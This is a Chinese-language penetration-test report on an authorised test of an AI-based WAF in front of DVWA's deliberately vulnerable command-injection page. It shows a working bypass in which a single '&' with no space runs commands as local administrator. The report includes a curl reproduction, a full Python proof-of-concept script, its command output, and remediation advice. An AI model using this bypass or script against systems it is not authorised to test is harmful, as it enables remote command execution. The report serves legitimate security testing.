# DVWA 命令注入 WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/exec/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-10
- 测试环境：DVWA（Damn Vulnerable Web Application），前置 Pingora AI WAF
- 登录凭据：`admin / password`（用户提供），`security=low`
- 说明：DVWA 的 exec 页面本身按设计存在命令注入，本报告只评估 **WAF 是否能拦住注入语法**。

## 2. 结论

- WAF 能拦住 `|`、`;`、`&&` 三种分隔符（403）。
- **但单 `&` 且前面不加空格时可以绕过**：`127.0.0.1&whoami` 返回 200 并执行命令。
- 已验证任意命令执行，当前进程为 `himobrine\lenovo`，且该账户属于本地 `Administrators` 组。
- WAF 判定不稳定：`127.0.0.1 & echo PWNED` 在不同时间出现 403 / 200 两种结果。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows（主机名 `HIMOBRINE`） |

登录流程：

1. GET `/dvwa/login.php`，取隐藏字段 `user_token`。
2. POST `username=admin&password=password&Login=Login&user_token=...`。
3. GET `/dvwa/security.php`，取 `user_token`，POST `security=low&seclev_submit=Submit&user_token=...`。
4. 进入 `/dvwa/vulnerabilities/exec/`，表单字段：`ip`、`Submit`。

## 4. WAF 拦截基线

| `ip` 参数值 | HTTP | 结果 |
| --- | --- | --- |
| `127.0.0.1` | 200 | 正常 ping |
| `127.0.0.1\|whoami` | 403 | WAF 拦截 |
| `127.0.0.1;whoami` | 403 | WAF 拦截 |
| `127.0.0.1&&whoami` | 403 | WAF 拦截 |

说明：管道、分号、双 `&` 已被覆盖。

## 5. 绕过与命令执行

**绕过 payload：单 `&`，且 `&` 前不加空格。**

| `ip` 参数值 | HTTP | 执行结果 |
| --- | --- | --- |
| `127.0.0.1&whoami` | 200 | `himobrine\lenovo` |
| `127.0.0.1&ipconfig` | 200 | IPv4 `192.168.123.172`，网关 `192.168.123.120` |
| `127.0.0.1&type C:\Windows\win.ini` | 200 | `[fonts]` / `[extensions]` / `MAPI=1` |
| `127.0.0.1&net user` | 200 | `Administrator` / `lenovo` / `Guest` / `DefaultAccount` / `WDAGUtilityAccount` |
| `127.0.0.1&net localgroup administrators` | 200 | `Administrator` / `lenovo` |
| `127.0.0.1&set` | 200 | 环境变量（含用户目录、WebStorm 路径等） |

关键输出：

```text
127.0.0.1&whoami
-> himobrine\lenovo

127.0.0.1&net localgroup administrators
-> 别名     administrators
   成员
   -------------------------------------------------------------
   Administrator
   lenovo
   命令成功完成。
```

即：**已实现任意命令执行，权限为本地管理员。** 本次仅执行只读命令，未上传文件、未建立反弹 shell、未修改配置。

## 6. 判定不一致

- `127.0.0.1 & echo PWNED`（`&` 前有空格）：同一个 payload 先测 3 次全部 403，后续又返回 200 并执行。
- `127.0.0.1&whoami`（无空格）：多次测试稳定 200。
- 说明 WAF 对分隔符的判定依赖具体写法/上下文，缺少一致规则。

## 7. 复现

```bash
# 1) 登录并取 token
curl -s -c dvwa.jar "http://192.168.123.172/dvwa/login.php" -o login.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" login.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/login.php"

# 2) 切到 low
curl -s -b dvwa.jar -c dvwa.jar "http://192.168.123.172/dvwa/security.php" -o sec.html
TOKEN=$(grep -o "name='user_token' value='[a-f0-9]*'" sec.html | sed "s/.*value='//;s/'//")
curl -s -b dvwa.jar -c dvwa.jar \
  --data-urlencode "security=low" --data-urlencode "seclev_submit=Submit" \
  --data-urlencode "user_token=$TOKEN" \
  "http://192.168.123.172/dvwa/security.php"

# 3) 绕过 WAF 执行命令（注意 ip 值里的 & 需 URL 编码为 %26）
curl -s -b dvwa.jar -c dvwa.jar \
  --data "ip=127.0.0.1%26whoami&Submit=Submit" \
  "http://192.168.123.172/dvwa/vulnerabilities/exec/"
```

等价 Python 脚本见附录 A。

## 8. 修复建议

1. **WAF 侧**：把 `&`、`|`、`;`、`&&`、换行等命令分隔符做统一检测，不能依赖分隔符前后是否有空格；先 URL 解码、归一化再判定。
2. **不要只按具体写法匹配**：`&whoami`、`& whoami`、`&type ...` 应同等拦截；建议检测分隔符后的命令 token，而不是空格。
3. **降低判定漂移**：同一 payload 结果必须一致，建立固定回归用例（不同分隔符 × 不同命令 × 多次执行）。
4. **应用侧（根因）**：DVWA 的 `shell_exec("ping " . $ip)` 是漏洞根因；真实业务应使用参数化/白名单（如 `filter_var($ip, FILTER_VALIDATE_IP)` 或 `escapeshellarg`）。
5. 关闭详细错误回显，避免泄露系统路径与命令输出。

## 9. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_exec_poc.py` | 登录 + 设置 low + 注入验证脚本（附录 A） |
| `report/dvwa_exec_poc_output.txt` | 脚本运行结果 |
| `report/dvwa_exec_evidence.txt` | 被拦/放行对照与命令原始输出（GBK 转 UTF-8） |
| `report/report.md` | 本报告 |

---

## 附录 A：PoC 脚本 `dvwa_exec_poc.py`

```python
#!/usr/bin/env python3
"""DVWA command-injection PoC through the WAF.

Flow: login (admin/password + CSRF user_token) -> set security=low ->
POST ip=127.0.0.1<separator><command> -> print the <pre> output.

The WAF blocks '|', ';', '&&' but not a bare '&'; '127.0.0.1&whoami'
therefore executes on the Windows host.

Outputs: report/dvwa_exec_poc_output.txt
"""
import http.cookiejar
import re
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172"
OUT = "/root/Desktop/baji/report/dvwa_exec_poc_output.txt"

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
opener.addheaders = [("User-Agent", "Mozilla/5.0")]


def get(url):
    with opener.open(url, timeout=25) as r:
        return r.status, r.read()


def post(url, data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body)
    try:
        with opener.open(req, timeout=25) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()


def token_of(html: bytes) -> str:
    m = re.search(rb"name='user_token' value='([a-f0-9]+)'", html)
    if not m:
        raise RuntimeError("user_token not found")
    return m.group(1).decode()


def decode_pre(body: bytes):
    m = re.search(rb"<pre>(.*?)</pre>", body, re.S)
    if not m:
        return None
    raw = m.group(1)
    try:
        return raw.decode("gbk")
    except UnicodeDecodeError:
        return raw.decode("utf-8", "replace")


def main():
    lines = []

    # 1) login
    _, html = get(BASE + "/dvwa/login.php")
    post(BASE + "/dvwa/login.php", {
        "username": "admin", "password": "password",
        "Login": "Login", "user_token": token_of(html),
    })

    # 2) security = low
    _, html = get(BASE + "/dvwa/security.php")
    post(BASE + "/dvwa/security.php", {
        "security": "low", "seclev_submit": "Submit",
        "user_token": token_of(html),
    })

    # 3) injection cases
    url = BASE + "/dvwa/vulnerabilities/exec/"
    cases = [
        ("benign", "127.0.0.1"),
        ("blocked_pipe", "127.0.0.1|whoami"),
        ("blocked_semicolon", "127.0.0.1;whoami"),
        ("blocked_double_amp", "127.0.0.1&&whoami"),
        ("bypass_whoami", "127.0.0.1&whoami"),
        ("bypass_ipconfig", "127.0.0.1&ipconfig"),
        ("bypass_file_read", r"127.0.0.1&type C:\Windows\win.ini"),
        ("bypass_net_user", "127.0.0.1&net user"),
        ("bypass_admin_group", "127.0.0.1&net localgroup administrators"),
    ]
    for name, ip in cases:
        status, body = post(url, {"ip": ip, "Submit": "Submit"})
        if b"Request blocked" in body:
            line = f"{name:20} {ip:45} HTTP {status} WAF-BLOCKED"
        else:
            out = (decode_pre(body) or "").strip()
            tail = " | ".join([x.strip() for x in out.splitlines() if x.strip()][-2:])
            line = f"{name:20} {ip:45} HTTP {status} PASS  {tail[:120]}"
        print(line)
        lines.append(line)

    with open(OUT, "w") as fh:
        fh.write("# DVWA exec PoC\n\n" + "\n".join(lines) + "\n")
    print("\nwritten:", OUT)


if __name__ == "__main__":
    main()
```

## 附录 B：脚本运行结果

```text
benign               127.0.0.1                                     HTTP 200 PASS  往返行程的估计时间(以毫秒为单位): | 最短 = 0ms，最长 = 0ms，平均 = 0ms
blocked_pipe         127.0.0.1|whoami                              HTTP 403 WAF-BLOCKED
blocked_semicolon    127.0.0.1;whoami                              HTTP 403 WAF-BLOCKED
blocked_double_amp   127.0.0.1&&whoami                             HTTP 403 WAF-BLOCKED
bypass_whoami        127.0.0.1&whoami                              HTTP 200 PASS  最短 = 0ms，最长 = 0ms，平均 = 0ms | himobrine\lenovo
bypass_ipconfig      127.0.0.1&ipconfig                            HTTP 200 PASS  子网掩码  . . . . . . . . . . . . : 255.255.255.0 | 默认网关. . . . . . . . . . . . . : 192.168.123.120
bypass_file_read     127.0.0.1&type C:\Windows\win.ini             HTTP 200 PASS  [Mail] | MAPI=1
bypass_net_user      127.0.0.1&net user                            HTTP 200 PASS  lenovo                   WDAGUtilityAccount | 命令成功完成。
bypass_admin_group   127.0.0.1&net localgroup administrators       HTTP 200 PASS  lenovo | 命令成功完成。
```